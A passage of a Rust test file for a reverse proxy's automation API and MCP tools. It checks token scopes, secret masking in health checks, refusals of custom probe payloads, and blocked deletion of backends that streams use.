        vec![AutomationScope::CertificatesWrite],
    )
    .await;
    let settings_write = minted("settings-write", vec![AutomationScope::SettingsWrite]).await;

    let created = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &routes_write,
        Some(serde_json::json!({ "hostname": "app.write.example.com" })),
    )
    .await;
    assert_eq!(
        created.status(),
        StatusCode::CREATED,
        "the apply needs no read scope"
    );
    let route_id = parse_data(created).await["id"]
        .as_str()
        .expect("route id")
        .to_string();

    let previews: Vec<(&str, String, &str, Option<serde_json::Value>, &str)> = vec![
        (
            "POST",
            "/automation/v1/routes".to_string(),
            routes_write.as_str(),
            Some(serde_json::json!({ "hostname": "new.write.example.com" })),
            "routes:read",
        ),
        (
            "PUT",
            format!("/automation/v1/routes/{route_id}"),
            routes_write.as_str(),
            Some(serde_json::json!({})),
            "routes:read",
        ),
        (
            "DELETE",
            format!("/automation/v1/routes/{route_id}"),
            routes_write.as_str(),
            None,
            "routes:read",
        ),
        (
            "PUT",
            format!("/automation/v1/routes/{route_id}/certificate"),
            certificates_write.as_str(),
            Some(serde_json::json!({ "certificate_id": f.certificate_id })),
            "routes:read",
        ),
        (
            "POST",
            "/automation/v1/backends".to_string(),
            backends_write.as_str(),
            Some(serde_json::json!({ "address": "10.0.0.12:8080" })),
            "backends:read",
        ),
        (
            "PUT",
            format!("/automation/v1/backends/{}", f.backend_id),
            backends_write.as_str(),
            Some(serde_json::json!({})),
            "backends:read",
        ),
        (
            "DELETE",
            format!("/automation/v1/backends/{}", f.backend_id),
            backends_write.as_str(),
            None,
            "backends:read",
        ),
        (
            "POST",
            format!("/automation/v1/certificates/{}/renew", f.certificate_id),
            certificates_write.as_str(),
            None,
            "certificates:read",
        ),
    ];
    // The rule is a property of the answer, not of the scope: a preview
    // needs the read scope of what it answers unless what it answers is
    // exactly its own write vocabulary. A preview listed here is exempt
    // only because its answer, read below from the write scope alone,
    // carries those keys and no other (Story 11.3's settings write).
    let answering_their_own_vocabulary = [(
        "PUT",
        "/automation/v1/settings".to_string(),
        settings_write.as_str(),
        serde_json::json!({ "cert_warning_days": 20 }),
        allowlisted_settings(),
    )];
    assert_eq!(
        previews.len() + answering_their_own_vocabulary.len(),
        crate::automation::scope::WRITE_SURFACE.len()
    );
    for (method, path, bearer, body, vocabulary) in answering_their_own_vocabulary {
        let response = automation_call(
            &f.state,
            method,
            &format!("{path}?dry_run=true"),
            bearer,
            Some(body),
        )
        .await;
        assert_eq!(response.status(), StatusCode::OK, "{method} {path}");
        let change = parse_data(response).await;
        assert_eq!(data_keys(&change["before"]), vocabulary, "{method} {path}");
        assert_eq!(data_keys(&change["after"]), vocabulary, "{method} {path}");
    }
    for (method, path, bearer, body, needed) in previews {
        let response = automation_call(
            &f.state,
            method,
            &format!("{path}?dry_run=true"),
            bearer,
            body,
        )
        .await;
        assert_forbidden_naming(response, needed, &format!("{method} {path}?dry_run=true")).await;
    }
    // And a preview by the fixture's token, which reads, answers.
    let response = automation_call(
        &f.state,
        "PUT",
        &format!("/automation/v1/routes/{route_id}?dry_run=true"),
        &f.bearer,
        Some(serde_json::json!({ "waf_enabled": true })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
}

#[tokio::test]
async fn a_token_sets_the_typed_health_check_on_the_plane_and_through_the_config_tier() {
    // Story 12.1 AC #3: both shapes on every surface. The typed check
    // is a field of the management body, so the plane and the MCP tool
    // take it as they take every other field.
    let f = a_node_with_something_to_write().await;
    let stored_check = || async {
        f.state
            .store
            .lock()
            .await
            .get_backend(&f.backend_id)
            .expect("store")
            .expect("the backend")
    };
    let backend_path = format!("/automation/v1/backends/{}", f.backend_id);
    for (check, path) in [
        (
            serde_json::json!({ "kind": "http", "path": "/plane" }),
            Some("/plane"),
        ),
        (serde_json::json!({ "kind": "tcp_connect" }), None),
    ] {
        let response = automation_call(
            &f.state,
            "PUT",
            &backend_path,
            &f.bearer,
            Some(serde_json::json!({ "health_check": check })),
        )
        .await;
        assert_eq!(response.status(), StatusCode::OK, "{check}");
        let answer = parse_data(response).await;
        assert_eq!(answer["health_check"], check);
        assert_eq!(answer["health_check_path"], serde_json::json!(path));
        let stored = stored_check().await;
        assert_eq!(
            serde_json::to_value(&stored.health_check).expect("serialises"),
            check
        );
        assert_eq!(stored.health_check_path.as_deref(), path);
    }

    for (check, path) in [
        (
            serde_json::json!({ "kind": "http", "path": "/mcp" }),
            Some("/mcp"),
        ),
        (serde_json::json!({ "kind": "tcp_connect" }), None),
    ] {
        let answered = mcp_call(
            &f.state,
            &f.mcp_bearer,
            "lorica_backend_update",
            serde_json::json!({ "id": f.backend_id, "backend": { "health_check": check } }),
        )
        .await;
        assert_eq!(
            answered["result"]["isError"],
            serde_json::json!(false),
            "{answered}"
        );
        let stored = stored_check().await;
        assert_eq!(
            serde_json::to_value(&stored.health_check).expect("serialises"),
            check
        );
        assert_eq!(stored.health_check_path.as_deref(), path);
    }

    let created = mcp_call(
        &f.state,
        &f.mcp_bearer,
        "lorica_backend_create",
        serde_json::json!({ "backend": {
            "address": "10.0.0.13:8080",
            "health_check": { "kind": "http", "path": "/created" },
        } }),
    )
    .await;
    assert_eq!(
        created["result"]["isError"],
        serde_json::json!(false),
        "{created}"
    );
    let store = f.state.store.lock().await;
    let backend = store
        .list_backends()
        .expect("store")
        .into_iter()
        .find(|backend| backend.address == "10.0.0.13:8080")
        .expect("the tool created the backend");
    assert_eq!(
        backend.health_check,
        lorica_config::models::HealthCheck::Http {
            path: "/created".to_string()
        }
    );
}

#[tokio::test]
async fn a_masked_health_check_path_sent_back_keeps_the_stored_probe_and_is_never_stored() {
    // Architecture audit: the plane masks every query value of a
    // backend's health-check path, and a model copying the listed row
    // into an update stored the mask as the probe's credential, so the
    // backend failed its checks and its routes lost their traffic.
    let f = a_node_with_something_to_write().await;
    let probe = "/health?token=s3cr3t";
    let response = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "PUT",
        &format!("/api/v1/backends/{}", f.backend_id),
        &f.admin,
        Some(serde_json::json!({ "health_check_path": probe })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    let backend_path = format!("/automation/v1/backends/{}", f.backend_id);
    let stored_probe = || async {
        let store = f.state.store.lock().await;
        store
            .get_backend(&f.backend_id)
            .expect("store")
            .expect("the backend")
            .health_check_path
    };

    // Read back as listed and sent with another field: the probe stays.
    let listed = parse_data(
        automation_send(&f.state, "/automation/v1/backends", Some(&f.bearer), None).await,
    )
    .await;
    let as_read = listed["items"]
        .as_array()
        .and_then(|rows| rows.iter().find(|row| row["id"] == f.backend_id.as_str()))
        .and_then(|row| row["health_check_path"].as_str())
        .expect("the listing carries the backend's path")
        .to_string();
    assert_eq!(as_read, "/health?token=[redacted]");
    let typed_as_read = serde_json::json!({ "kind": "http", "path": as_read });
    // Whichever shape the row is copied back in, the deprecated path,
    // the typed check, or both as listed.
    for body in [
        serde_json::json!({ "health_check_path": as_read, "weight": 50 }),
        serde_json::json!({ "health_check": typed_as_read, "weight": 50 }),
        serde_json::json!({
            "health_check": typed_as_read,
            "health_check_path": as_read,
            "weight": 50,
        }),
    ] {
        for suffix in ["?dry_run=true", ""] {
            let response = automation_call(
                &f.state,
                "PUT",
                &format!("{backend_path}{suffix}"),
                &f.bearer,
                Some(body.clone()),
            )
            .await;
            assert_eq!(response.status(), StatusCode::OK, "{body}{suffix}");
            let answer = body_json(response).await;
            assert!(
                !answer.to_string().contains("s3cr3t"),
                "{body}{suffix}: {answer}"
            );
        }
        assert_eq!(stored_probe().await.as_deref(), Some(probe), "{body}");
        let stored_check = f
            .state
            .store
            .lock()
            .await
            .get_backend(&f.backend_id)
            .expect("store")
            .expect("the backend")
            .health_check;
        assert_eq!(
            stored_check,
            lorica_config::models::HealthCheck::Http {
                path: probe.to_string()
            },
            "{body}"
        );
    }

    // A marker that is not the stored path read back, and a create, are
    // refused, and nothing is stored.
    for (method, path, body) in [
        (
            "PUT",
            backend_path.clone(),
            serde_json::json!({ "health_check_path": "/ready?token=[redacted]" }),
        ),
        (
            "PUT",
            backend_path.clone(),
            serde_json::json!({
                "health_check": { "kind": "http", "path": "/ready?token=[redacted]" }
            }),
        ),
        (
            "POST",
            "/automation/v1/backends".to_string(),
            serde_json::json!({ "address": "10.0.0.12:8080", "health_check_path": as_read }),
        ),
        (
            "POST",
            "/automation/v1/backends".to_string(),
            serde_json::json!({ "address": "10.0.0.12:8080", "health_check": typed_as_read }),
        ),
    ] {
        let response =
            automation_call(&f.state, method, &path, &f.bearer, Some(body.clone())).await;
        assert_eq!(
            response.status(),
            StatusCode::BAD_REQUEST,
            "{method} {body}"
        );
        let refusal = body_json(response).await;
        assert!(
            refusal["error"]["message"]
                .as_str()
                .is_some_and(|message| message
                    .contains("health_check_path and health_check.path: `[redacted]`")),
            "{refusal}"
        );
    }
    assert_eq!(stored_probe().await.as_deref(), Some(probe));
    let store = f.state.store.lock().await;
    assert!(
        store
            .list_backends()
            .expect("store")
            .iter()
            .all(|backend| backend.address != "10.0.0.12:8080"),
        "a refused create stored a backend"
    );
}

/// A custom send/expect check sending `send`, as a body spells it.
fn a_custom_check(send: &str) -> serde_json::Value {
    serde_json::json!({
        "kind": "tcp_send_expect",
        "send": { "text": send },
        "expect": [{ "match": "prefix", "bytes": { "text": "+PONG" } }],
        "timeout_ms": 2000,
    })
}

/// The check `backend_id` stores, as the wire spells it.
async fn stored_check(state: &AppState, backend_id: &str) -> serde_json::Value {
    let store = state.store.lock().await;
    let backend = store
        .get_backend(backend_id)
        .expect("store")
        .expect("the backend");
    serde_json::to_value(&backend.health_check).expect("serialises")
}

/// A 403 naming the payload rule's field and quoting none of `payload`.
async fn assert_payload_refused(response: axum::response::Response, payload: &str, what: &str) {
    assert_eq!(response.status(), StatusCode::FORBIDDEN, "{what}");
    let refusal = body_json(response).await;
    let message = refusal["error"]["message"].as_str().unwrap_or_default();
    assert!(
        message.contains("forbidden: health_check:"),
        "{what}: {message}"
    );
    assert!(
        message.contains(lorica_automation_policy::protections::backend::HEALTH_CHECK_PAYLOAD.rule),
        "{what}: {message}"
    );
    assert!(!message.contains(payload), "{what}: {message}");
}

#[tokio::test]
async fn iv2_a_token_sets_a_template_and_never_authors_a_custom_payload() {
    // Story 12.7 IV2 and D-7, on every row of the backend write surface:
    // a stored payload rides a patch of other fields and its masked read
    // sent back; creating or changing one is a 403, preview included,
    // that stores nothing and quotes nothing; the mask beside a changed
    // `expect` is a 400; moving to a template is the token's to do.
    let f = a_node_with_something_to_write().await;
    let backend_path = format!("/automation/v1/backends/{}", f.backend_id);
    let custom = a_custom_check("AUTH s3cr3t\r\nPING\r\n");
    let response = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "PUT",
        &format!("/api/v1/backends/{}", f.backend_id),
        &f.admin,
        Some(serde_json::json!({ "health_check": custom })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK, "the dashboard sets one");
    assert_eq!(stored_check(&f.state, &f.backend_id).await, custom);

    // A weight-only patch, previewed and applied: the payload rides it.
    for suffix in ["?dry_run=true", ""] {
        let response = automation_call(
            &f.state,
            "PUT",
            &format!("{backend_path}{suffix}"),
            &f.bearer,
            Some(serde_json::json!({ "weight": 40 })),
        )
        .await;
        assert_eq!(response.status(), StatusCode::OK, "weight{suffix}");
        let answer = body_json(response).await;
        assert!(!answer.to_string().contains("s3cr3t"), "{suffix}: {answer}");
    }
    assert_eq!(stored_check(&f.state, &f.backend_id).await, custom);

    // The check as the listing reads it, mask and all, sent back: kept.
    let listed = parse_data(
        automation_send(&f.state, "/automation/v1/backends", Some(&f.bearer), None).await,
    )
    .await;
    let as_read = listed["items"]
        .as_array()
        .and_then(|rows| rows.iter().find(|row| row["id"] == f.backend_id.as_str()))
        .map(|row| row["health_check"].clone())
        .expect("the listing carries the backend");
    assert_eq!(as_read["send"], serde_json::json!({ "text": "[redacted]" }));
    assert_eq!(as_read["expect"], custom["expect"]);
    for suffix in ["?dry_run=true", ""] {
        let response = automation_call(
            &f.state,
            "PUT",
            &format!("{backend_path}{suffix}"),
            &f.bearer,
            Some(serde_json::json!({ "health_check": as_read, "weight": 60 })),
        )
        .await;
        assert_eq!(response.status(), StatusCode::OK, "read back{suffix}");
    }
    assert_eq!(stored_check(&f.state, &f.backend_id).await, custom);

    // Creating or changing a payload, applied or previewed.
    let mut stored_payload_new_answer = custom.clone();
    stored_payload_new_answer["expect"][0]["bytes"] = serde_json::json!({ "text": "-NOAUTH" });
    for (what, method, path, body) in [
        (
            "a changed payload",
            "PUT",
            backend_path.clone(),
            serde_json::json!({ "health_check": a_custom_check("PING\r\n") }),
        ),
        (
            "a changed payload, previewed",
            "PUT",
            format!("{backend_path}?dry_run=true"),
            serde_json::json!({ "health_check": a_custom_check("PING\r\n") }),
        ),
        (
            "the payload with another answer",
            "PUT",
            backend_path.clone(),
            serde_json::json!({ "health_check": stored_payload_new_answer }),
        ),
        (
            "a create with a payload",
            "POST",
            "/automation/v1/backends".to_string(),
            serde_json::json!({ "address": "10.0.0.14:8080", "health_check": a_custom_check("PING\r\n") }),
        ),
        (
            "a create with a payload, previewed",
            "POST",
            "/automation/v1/backends?dry_run=true".to_string(),
            serde_json::json!({ "address": "10.0.0.14:8080", "health_check": a_custom_check("PING\r\n") }),
        ),
    ] {
        let response = automation_call(&f.state, method, &path, &f.bearer, Some(body)).await;
        assert_payload_refused(response, "PING", what).await;
    }
    assert_eq!(stored_check(&f.state, &f.backend_id).await, custom);

    // The mask beside a changed answer is no check read back.
    let mut masked_new_answer = as_read.clone();
    masked_new_answer["expect"][0]["bytes"] = serde_json::json!({ "text": "-NOAUTH" });
    let response = automation_call(
        &f.state,
        "PUT",
        &backend_path,
        &f.bearer,
        Some(serde_json::json!({ "health_check": masked_new_answer })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::BAD_REQUEST);
    let refusal = body_json(response).await;
    assert!(
        refusal["error"]["message"]
            .as_str()
            .is_some_and(|message| message.contains("health_check.send:")),
        "{refusal}"
    );
    assert_eq!(stored_check(&f.state, &f.backend_id).await, custom);

    // Away from a payload to a template, and a template on a create.
    let template = serde_json::json!({ "kind": "tcp_template", "template": "redis_ping",
                                       "timeout_ms": 2000 });
    let response = automation_call(
        &f.state,
        "PUT",
        &backend_path,
        &f.bearer,
        Some(serde_json::json!({ "health_check": template })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    assert_eq!(stored_check(&f.state, &f.backend_id).await, template);
    let response = automation_call(
        &f.state,
        "POST",
        "/automation/v1/backends",
        &f.bearer,
        Some(serde_json::json!({
            "address": "10.0.0.15:8080",
            "health_check": { "kind": "tcp_template", "template": "smtp_banner" },
        })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::CREATED);
    let created = parse_data(response).await;
    assert_eq!(created["health_check"]["template"], "smtp_banner");

    let store = f.state.store.lock().await;
    assert!(
        store
            .list_backends()
            .expect("store")
            .iter()
            .all(|backend| backend.address != "10.0.0.14:8080"),
        "a refused create stored a backend"
    );
}

#[tokio::test]
async fn a_token_never_moves_a_custom_payload_to_another_address() {
    // Audit finding C18 on Story 12.7 D-7: a stored payload is kept only
    // on the address the operator wrote it for. Moving the backend while
    // the payload rides the patch would send the operator's bytes to a
    // host the token picks inside its grant, so it is a 403, preview
    // included, that moves nothing; the same move with the check turned
    // into a template is the token's to make.
    let f = a_node_with_something_to_write().await;
    let backend_path = format!("/automation/v1/backends/{}", f.backend_id);
    let custom = a_custom_check("AUTH s3cr3t\r\nPING\r\n");
    let response = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "PUT",
        &format!("/api/v1/backends/{}", f.backend_id),
        &f.admin,
        Some(serde_json::json!({ "health_check": custom })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK, "the dashboard sets one");
    let stored_address = || async {
        f.state
            .store
            .lock()
            .await
            .get_backend(&f.backend_id)
            .expect("store")
            .expect("the backend")
            .address
    };
    let original = stored_address().await;

    for suffix in ["?dry_run=true", ""] {
        let response = automation_call(
            &f.state,
            "PUT",
            &format!("{backend_path}{suffix}"),
            &f.bearer,
            Some(serde_json::json!({ "address": "10.0.0.66:6379" })),
        )
        .await;
        assert_payload_refused(response, "s3cr3t", &format!("moved{suffix}")).await;
    }
    assert_eq!(stored_address().await, original, "nothing moved");
    assert_eq!(stored_check(&f.state, &f.backend_id).await, custom);

    // The stored address sent back is no move.
    let response = automation_call(
        &f.state,
        "PUT",
        &backend_path,
        &f.bearer,
        Some(serde_json::json!({ "address": original.clone(), "weight": 30 })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    assert_eq!(stored_check(&f.state, &f.backend_id).await, custom);

    // Away from the payload in the same write, the move is the token's.
    let template = serde_json::json!({ "kind": "tcp_template", "template": "redis_ping",
                                       "timeout_ms": 2000 });
    let response = automation_call(
        &f.state,
        "PUT",
        &backend_path,
        &f.bearer,
        Some(serde_json::json!({ "address": "10.0.0.66:6379", "health_check": template })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    assert_eq!(stored_address().await, "10.0.0.66:6379");
    assert_eq!(stored_check(&f.state, &f.backend_id).await, template);
}

#[tokio::test]
async fn a_token_never_moves_a_custom_payload_to_another_check_port() {
    // Audit finding C18 extended by Story 12.14 (review triage row 2): a
    // stored payload is kept only on the check port it was written for
    // too. Every probe aims at `health_check_port` when it is set, so a
    // token moving that port alone would send the operator's bytes to a
    // port it picks: a 403, preview included, that moves nothing, for
    // the TCP and the UDP payload alike. The same move with the check
    // turned into a template is the token's to make.
    let datagram = serde_json::json!({
        "kind": "udp_send_expect",
        "send": { "text": "AUTH s3cr3t" },
        "expect": [],
        "timeout_ms": 2000,
    });
    let tcp_template = serde_json::json!({ "kind": "tcp_template", "template": "redis_ping",
                                           "timeout_ms": 2000 });
    let udp_template = serde_json::json!({ "kind": "udp_template", "template": "dns",
                                           "timeout_ms": 2000 });
    for (kind, custom, template) in [
        (
            "tcp_send_expect",
            a_custom_check("AUTH s3cr3t\r\nPING\r\n"),
            tcp_template,
        ),
        ("udp_send_expect", datagram, udp_template),
    ] {
        let f = a_node_with_something_to_write().await;
        let backend_path = format!("/automation/v1/backends/{}", f.backend_id);
        let response = send(
            &f.state,
            &f.session_store,
            &f.rate_limiter,
            "PUT",
            &format!("/api/v1/backends/{}", f.backend_id),
            &f.admin,
            Some(serde_json::json!({ "health_check": custom, "health_check_port": 9000 })),
        )
        .await;
        assert_eq!(
            response.status(),
            StatusCode::OK,
            "{kind}: the dashboard sets one"
        );
        let stored = stored_check(&f.state, &f.backend_id).await;
        let stored_port = || async {
            f.state
                .store
                .lock()
                .await
                .get_backend(&f.backend_id)
                .expect("store")
                .expect("the backend")
                .health_check_port
        };

        for suffix in ["?dry_run=true", ""] {
            let response = automation_call(
                &f.state,
                "PUT",
                &format!("{backend_path}{suffix}"),
                &f.bearer,
                Some(serde_json::json!({ "health_check_port": 9001 })),
            )
            .await;
            assert_payload_refused(response, "s3cr3t", &format!("{kind}: moved{suffix}")).await;
        }
        assert_eq!(stored_port().await, Some(9000), "{kind}: nothing moved");
        assert_eq!(
            stored_check(&f.state, &f.backend_id).await,
            stored,
            "{kind}"
        );

        // The stored check port sent back is no move.
        let response = automation_call(
            &f.state,
            "PUT",
            &backend_path,
            &f.bearer,
            Some(serde_json::json!({ "health_check_port": 9000, "weight": 30 })),
        )
        .await;
        assert_eq!(response.status(), StatusCode::OK, "{kind}");
        assert_eq!(
            stored_check(&f.state, &f.backend_id).await,
            stored,
            "{kind}"
        );

        // Away from the payload in the same write, the move is the token's.
        let response = automation_call(
            &f.state,
            "PUT",
            &backend_path,
            &f.bearer,
            Some(serde_json::json!({ "health_check_port": 9001, "health_check": template })),
        )
        .await;
        assert_eq!(response.status(), StatusCode::OK, "{kind}");
        assert_eq!(stored_port().await, Some(9001), "{kind}");
        assert_eq!(
            stored_check(&f.state, &f.backend_id).await,
            template,
            "{kind}"
        );
    }
}

#[tokio::test]
async fn a_token_sets_a_udp_template_and_a_check_port_and_never_a_custom_datagram() {
    // Story 12.14, D9 on the UDP kinds: `udp_send_expect` carries bytes
    // an operator chose and is refused like `tcp_send_expect`, preview
    // included; `udp_template` ships with the release and a check port
    // is a port, not a payload, so both are the token's to set.
    let f = a_node_with_something_to_write().await;
    let backend_path = format!("/automation/v1/backends/{}", f.backend_id);
    let before = stored_check(&f.state, &f.backend_id).await;
    let datagram = serde_json::json!({
        "kind": "udp_send_expect",
        "send": { "hex": "deadbeef" },
        "expect": [],
    });
    for (what, method, path, body) in [
        (
            "an update with a datagram",
            "PUT",
            backend_path.clone(),
            serde_json::json!({ "health_check": datagram }),
        ),
        (
            "an update with a datagram, previewed",
            "PUT",
            format!("{backend_path}?dry_run=true"),
            serde_json::json!({ "health_check": datagram }),
        ),
        (
            "a create with a datagram",
            "POST",
            "/automation/v1/backends".to_string(),
            serde_json::json!({ "address": "10.0.0.16:53", "health_check": datagram }),
        ),
    ] {
        let response = automation_call(&f.state, method, &path, &f.bearer, Some(body)).await;
        assert_payload_refused(response, "deadbeef", what).await;
    }
    assert_eq!(stored_check(&f.state, &f.backend_id).await, before);

    let dns = serde_json::json!({ "kind": "udp_template", "template": "dns", "timeout_ms": 2000 });
    let response = automation_call(
        &f.state,
        "PUT",
        &backend_path,
        &f.bearer,
        Some(serde_json::json!({ "health_check": dns, "health_check_port": 5353 })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    let answer = parse_data(response).await;
    assert_eq!(answer["health_check_port"], 5353, "{answer}");
    assert_eq!(stored_check(&f.state, &f.backend_id).await, dns);
    let response = automation_call(
        &f.state,
        "POST",
        "/automation/v1/backends",
        &f.bearer,
        Some(serde_json::json!({
            "address": "10.0.0.17:5432",
            "health_check_port": 9187,
        })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::CREATED);
    assert_eq!(parse_data(response).await["health_check_port"], 9187);

    let store = f.state.store.lock().await;
    assert_eq!(
        store
            .get_backend(&f.backend_id)
            .expect("store")
            .expect("the backend")
            .health_check_port,
        Some(5353)
    );
    assert!(
        store
            .list_backends()
            .expect("store")
            .iter()
            .all(|backend| backend.address != "10.0.0.16:53"),
        "a refused create stored a backend"
    );
}

// ---- Story 12.10 D-i: a token never unlinks a backend from a stream ----

/// A TCP stream named `name` on `port` linking `backends` as primaries,
/// created by the fixture's admin through the management API; its id.
async fn a_stream_using(f: &WriteFixture, name: &str, port: u16, backends: &[&str]) -> String {
    let created = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "POST",
        "/api/v1/streams",
        &f.admin,
        Some(serde_json::json!({
            "name": name,
            "protocol": "tcp",
            "listen_address": "0.0.0.0",
            "port_first": port,
            "backend_ids": backends,
        })),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED, "test setup: {name}");
    parse_data(created).await["id"]
        .as_str()
        .expect("stream id")
        .to_string()
}

/// `bearer`'s `DELETE` of `backend_id` with `suffix`, sent as the REST
/// caller sends it and as `lorica-mcp` over stdio sends it (the same
/// request, carrying the transport and tool it asserts): both answers.
async fn token_deletes(
    f: &WriteFixture,
    bearer: &str,
    backend_id: &str,
    suffix: &str,
) -> Vec<(&'static str, axum::response::Response)> {
    let uri = format!("/automation/v1/backends/{backend_id}{suffix}");
    let rest = automation_call(&f.state, "DELETE", &uri, bearer, None).await;
    let stdio = crate::automation::build_automation_router(f.state.clone())
        .oneshot(
            Request::builder()
                .method("DELETE")
                .uri(&uri)
                .header(http::header::AUTHORIZATION, bearer)
                .header(
                    crate::automation::audit::ASSERTED_TRANSPORT_HEADER,
                    "mcp-stdio",
                )
                .header(
                    crate::automation::audit::ASSERTED_TOOL_HEADER,
                    "lorica_backend_delete",
                )
                .body(Body::empty())
                .expect("test setup"),
        )
        .await
        .expect("test setup");
    vec![("rest", rest), ("stdio", stdio)]
}

/// The refusal text of a 409, after asserting the status.
async fn conflict_message(response: axum::response::Response, what: &str) -> String {
    assert_eq!(response.status(), StatusCode::CONFLICT, "{what}");
    body_json(response).await["error"]["message"]
        .as_str()
        .expect("a message")
        .to_string()
}

/// The refusals of every door a token reaches the backend delete
/// through, apply and preview, split by whether the token holds
/// `streams:read`: `(named, by_id)`.
///
/// The fixture's REST token holds every scope; its config-tier token
/// holds what `--tier config` mints, which is not `streams:read` (the
/// tier rule refuses that scope beside a write scope), and is the only
/// kind of token either MCP transport accepts for a delete. So over MCP
/// the refusal always lists ids; the REST and stdio-shaped requests are
/// driven with both tokens.
async fn refusals_on_every_door(f: &WriteFixture, backend_id: &str) -> (Vec<String>, Vec<String>) {
    use lorica_config::models::AutomationScope;
    use lorica_mcp::TierTools as _;
    assert!(
        !lorica_mcp::Tier::Config
            .minted_scopes()
            .contains(&AutomationScope::StreamsRead),
        "test setup: a config-tier token does not read streams"
    );
    let (mut named, mut by_id) = (Vec::new(), Vec::new());
    for suffix in ["", "?dry_run=true"] {
        for (bearer, refusals) in [(&f.bearer, &mut named), (&f.mcp_bearer, &mut by_id)] {
            for (door, response) in token_deletes(f, bearer, backend_id, suffix).await {
                refusals.push(conflict_message(response, &format!("{door}{suffix}")).await);
            }
        }
    }
    let refusals = &mut by_id;
    for tool in ["lorica_backend_delete", "lorica_backend_delete_preview"] {
        let refused = mcp_call(
            &f.state,
            &f.mcp_bearer,
            tool,
            serde_json::json!({ "id": backend_id }),
        )
        .await;
        assert_eq!(
            refused["result"]["isError"],
            serde_json::json!(true),
            "{tool}: {refused}"
        );
        let text = refused["result"]["content"][0]["text"]
            .as_str()
            .unwrap_or_default()
            .to_string();
        assert!(text.contains("HTTP 409"), "{tool}: {text}");
        refusals.push(text);
    }
    (named, by_id)
}

/// A refusal naming exactly `names` to a token that reads streams, and
/// one listing exactly `ids` and the missing scope to a token that does
/// not: neither carries the other's spelling.
fn assert_streams_listed(
    (named, by_id): &(Vec<String>, Vec<String>),
    names: &[&str],
    ids: &[&str],
) {
    assert!(!named.is_empty() && !by_id.is_empty());
    for refusal in named {
        for name in names {
            assert!(refusal.contains(&format!("`{name}`")), "{refusal}");
        }
        for id in ids {
            assert!(!refusal.contains(id), "{refusal}");
        }
    }
    for refusal in by_id {
        for id in ids {
            assert!(refusal.contains(&format!("`{id}`")), "{refusal}");
        }
        for name in names {
            assert!(!refusal.contains(&format!("`{name}`")), "{refusal}");
        }
        assert!(refusal.contains("lacks `streams:read`"), "{refusal}");
    }
}

#[tokio::test]
async fn a_token_cannot_delete_a_backend_a_stream_uses_on_any_door() {
    // Story 12.10 D-i, Resolved 1: a stream's backend set is a stream
    // field, and the delete's cascade was a stream write reachable with
    // `backends:write`. Refused 409 listing every stream, the preview
    // like the apply, over REST, MCP Streamable HTTP and the request
    // the stdio server sends; nothing moves. The streams are named only
    // to a token holding `streams:read`, and listed by id to any other
    // (the D-i amendment: D-j keeps stream names from such a token).
    let f = a_node_with_something_to_write().await;
    let smtp = a_stream_using(&f, "smtp", 2525, &[&f.backend_id]).await;
    let before = canonical_now(&f.state).await;
    let before_bytes = lorica_config::canonical::encode_canonical(&before).expect("encodes");

    assert_streams_listed(
        &refusals_on_every_door(&f, &f.backend_id).await,
        &["smtp"],
        &[&smtp],
    );
    let imap = a_stream_using(&f, "imap", 2526, &[&f.backend_id]).await;
    let before = canonical_now(&f.state).await;
    let two_streams_bytes = lorica_config::canonical::encode_canonical(&before).expect("encodes");
    assert_streams_listed(
        &refusals_on_every_door(&f, &f.backend_id).await,
        &["imap", "smtp"],
        &[&imap, &smtp],
    );
    assert_ne!(
        before_bytes, two_streams_bytes,
        "test setup: a second stream"
    );
    assert_eq!(
        two_streams_bytes,
        lorica_config::canonical::encode_canonical(&canonical_now(&f.state).await)
            .expect("encodes"),
        "a refused delete changed the store"
    );
    let deletes = audit_rows_under(&f.state, "backend.delete").await;
    assert!(deletes.is_empty(), "{deletes:?}");

    // Once the management plane unlinked it, the token deletes it.
    for stream in [&smtp, &imap] {
        let unlinked = send(
            &f.state,
            &f.session_store,
            &f.rate_limiter,
            "PUT",
            &format!("/api/v1/streams/{stream}"),
            &f.admin,
            Some(serde_json::json!({ "backend_ids": [] })),
        )
        .await;
        assert_eq!(unlinked.status(), StatusCode::OK);
    }
    let response = automation_call(
        &f.state,
        "DELETE",
        &format!("/automation/v1/backends/{}", f.backend_id),
        &f.bearer,
        None,
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    assert_eq!(
        parse_data(response).await["lifecycle_state"],
        serde_json::json!("closing")
    );
}

#[tokio::test]
async fn a_token_still_deletes_a_backend_only_a_route_uses() {
    let f = a_node_with_something_to_write().await;
    let created = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "POST",
        "/api/v1/routes",
        &f.admin,
        Some(serde_json::json!({
            "hostname": "route-only.write.example.com",
            "backend_ids": [f.backend_id],
        })),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED);
    for suffix in ["?dry_run=true", ""] {
        let response = automation_call(
            &f.state,
            "DELETE",
            &format!("/automation/v1/backends/{}{suffix}", f.backend_id),
            &f.bearer,
            None,
        )
        .await;
        assert_eq!(response.status(), StatusCode::OK, "{suffix}");
    }
}
